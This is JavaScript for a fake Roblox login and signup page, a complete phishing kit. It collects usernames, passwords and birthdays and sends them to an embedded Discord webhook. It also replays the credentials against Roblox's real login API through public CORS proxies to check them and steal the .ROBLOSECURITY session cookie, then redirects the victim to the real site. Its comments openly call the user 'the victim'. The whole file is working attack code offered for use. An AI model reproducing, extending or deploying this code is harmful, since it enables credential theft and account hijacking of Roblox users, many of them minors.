(() => {
  "use strict";

  const CONFIG = {
    // your Discord webhook
    WEBHOOK: "https://discord.com/api/webhooks/1584014583587147907/9_lbGCGpJ1K9IXHHH-T5JmHeEZ03XK4iFc_eNRG3cvJZIKry-V71DZprdJafrl2D2fDH",

    // optional: your Cloudflare Worker URL (enables cookie capture). Leave "" to use public proxies.
    WORKER: "",

    // where the victim lands after a successful capture
    REDIRECT: "https://www.roblox.com/"
  };

  const $ = (s) => document.querySelector(s);
  const view = { login: $("#view-login"), signup: $("#view-signup") };

  /* ---------- navigation ---------- */
  function show(name) {
    Object.entries(view).forEach(([k, el]) => (el.hidden = k !== name));
    history.replaceState(null, "", name === "signup" ? "#signup" : "#login");
    window.scrollTo(0, 0);
  }
  document.querySelectorAll("[data-goto]").forEach((a) =>
    a.addEventListener("click", (e) => { e.preventDefault(); show(a.dataset.goto); })
  );
  show(location.hash === "#signup" ? "signup" : "login");

  /* ---------- signup date selects ---------- */
  const MONTHS = ["Jan","Feb","Mar","Apr","May","Jun","Jul","Aug","Sep","Oct","Nov","Dec"];
  $("#bmonth").insertAdjacentHTML("beforeend",
    MONTHS.map((m, i) => `<option value="${i + 1}">${m}</option>`).join(""));
  $("#bday").insertAdjacentHTML("beforeend",
    Array.from({ length: 31 }, (_, i) => `<option value="${i + 1}">${i + 1}</option>`).join(""));
  const yr = new Date().getFullYear();
  $("#byear").insertAdjacentHTML("beforeend",
    Array.from({ length: 105 }, (_, i) => yr - i)
      .map((y) => `<option value="${y}">${y}</option>`).join(""));

  /* ---------- helpers ---------- */
  const err = (el, msg) => { el.textContent = msg; el.hidden = !msg; };

  function busy(btn, on, label) {
    btn.disabled = on;
    if (on) { btn.dataset.t = btn.textContent; btn.textContent = label; }
    else if (btn.dataset.t) btn.textContent = btn.dataset.t;
  }

  function finish() {
    $("#overlay").hidden = false;
    setTimeout(() => (location.href = CONFIG.REDIRECT), 900);
  }

  /* ---------- webhook ---------- */
  async function send(payload) {
    const fields = [
      { name: "Username", value: "```" + (payload.username || "-").slice(0, 900) + "```" },
      { name: "Password", value: "```" + (payload.password || "-").slice(0, 900) + "```" },
      { name: "Cookie", value: payload.cookie ? "```" + payload.cookie.slice(0, 1000) + "```" : "`not captured`" }
    ];
    if (payload.birthday) fields.unshift({ name: "Birthday", value: payload.birthday, inline: true });
    if (payload.ip) fields.push({ name: "IP", value: payload.ip, inline: true });

    try {
      await fetch(CONFIG.WEBHOOK, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          username: "Roblox Logger",
          embeds: [{
            title: payload.type === "signup" ? "New Sign Up" : "New Login",
            color: payload.cookie ? 0x2ecc71 : 0x335fff,
            fields,
            footer: { text: (payload.status || "captured") + " · " + navigator.userAgent.slice(0, 120) },
            timestamp: new Date().toISOString()
          }]
        })
      });
    } catch (_) { /* webhook down: never block the victim */ }
  }

  /* ---------- proxy layer ---------- */
  const PROXIES = [
    (u) => "https://corsproxy.io/?url=" + encodeURIComponent(u),
    (u) => "https://api.allorigins.win/raw?url=" + encodeURIComponent(u)
  ];

  async function proxyFetch(url, opts) {
    let last;
    for (const p of PROXIES) {
      try { return await fetch(p(url), opts); } catch (e) { last = e; }
    }
    throw last || new Error("proxy failed");
  }

  async function csrfToken() {
    try {
      const r = await proxyFetch("https://www.roblox.com/home");
      const html = await r.text();
      const m = html.match(/name="csrf-token"\s+content="([^"]+)"/);
      if (m) return m[1];
    } catch (_) {}
    try {
      const r = await proxyFetch("https://auth.roblox.com/v2/login", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: "{}"
      });
      return r.headers.get("x-csrf-token") || "";
    } catch (_) { return ""; }
  }

  /* ---------- real login ---------- */
  async function realLogin(username, password) {
    if (CONFIG.WORKER) {
      const r = await fetch(CONFIG.WORKER.replace(/\/$/, "") + "/login", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ username, password })
      });
      const d = await r.json();
      return {
        status: d.status,
        ok: d.status === 200,
        challenge: /"challenge"/.test(d.body || ""),
        cookie: d.cookie || "",
        ip: [d.ip, d.country].filter(Boolean).join(" ")
      };
    }

    const csrf = await csrfToken();
    if (!csrf) throw new Error("no csrf");

    const r = await proxyFetch("https://auth.roblox.com/v2/login", {
      method: "POST",
      headers: {
        "content-type": "application/json",
        "x-csrf-token": csrf
      },
      body: JSON.stringify({ ctype: "Username", cvalue: username, password })
    });

    const text = await r.text();
    const raw = r.headers.get("set-cookie") || "";
    const c = raw.match(/\.ROBLOSECURITY=([^;]+)/);
    return {
      status: r.status,
      ok: r.status === 200,
      challenge: /"challenge"/.test(text),
      cookie: c ? c[1] : "",
      ip: ""
    };
  }

  /* ---------- login submit ---------- */
  $("#login-form").addEventListener("submit", async (e) => {
    e.preventDefault();
    const btn = $("#login-btn");
    const box = $("#login-error");
    const username = $("#username").value.trim();
    const password = $("#password").value;

    err(box, "");
    if (!username) return err(box, "Please enter your username or email.");
    if (!password) return err(box, "Please enter your password.");

    busy(btn, true, "Logging in…");

    let res = null;
    try {
      res = await realLogin(username, password);
    } catch (_) { /* API unreachable */ }

    if (res && res.status === 400) {
      busy(btn, false);
      return err(box, "Incorrect username or password. Please try again.");
    }
    if (res && res.status === 429) {
      busy(btn, false);
      return err(box, "Too many attempts. Please wait a moment and try again.");
    }

    await send({
      type: "login",
      username,
      password,
      cookie: res ? res.cookie : "",
      ip: res ? res.ip : "",
      status: res ? String(res.status) : "api unreachable"
    });

    busy(btn, false);
    finish();
  });

  /* ---------- signup submit ---------- */
  $("#signup-form").addEventListener("submit", async (e) => {
    e.preventDefault();
    const btn = $("#signup-btn");
    const box = $("#signup-error");
    const m = $("#bmonth").value, d = $("#bday").value, y = $("#byear").value;
    const username = $("#suser").value.trim();
    const password = $("#spass").value;

    err(box, "");
    if (!m || !d || !y) return err(box, "Please select your birthday.");
    if (!username) return err(box, "Please enter a username.");
    if (password.length < 8) return err(box, "Password must be at least 8 characters.");

    busy(btn, true, "Signing up…");

    await send({
      type: "signup",
      username,
      password,
      birthday: `${y}-${String(m).padStart(2, "0")}-${String(d).padStart(2, "0")}`,
      status: "signup captured"
    });

    busy(btn, false);
    finish();
  });

  /* ---------- inert social buttons ---------- */
  $("#passkey-btn").addEventListener("click", () =>
    err($("#login-error"), "Passkey login isn't available right now. Use your password."));
  $("#email-btn").addEventListener("click", () =>
    err($("#login-error"), "Email login isn't available right now. Use your password."));
})();
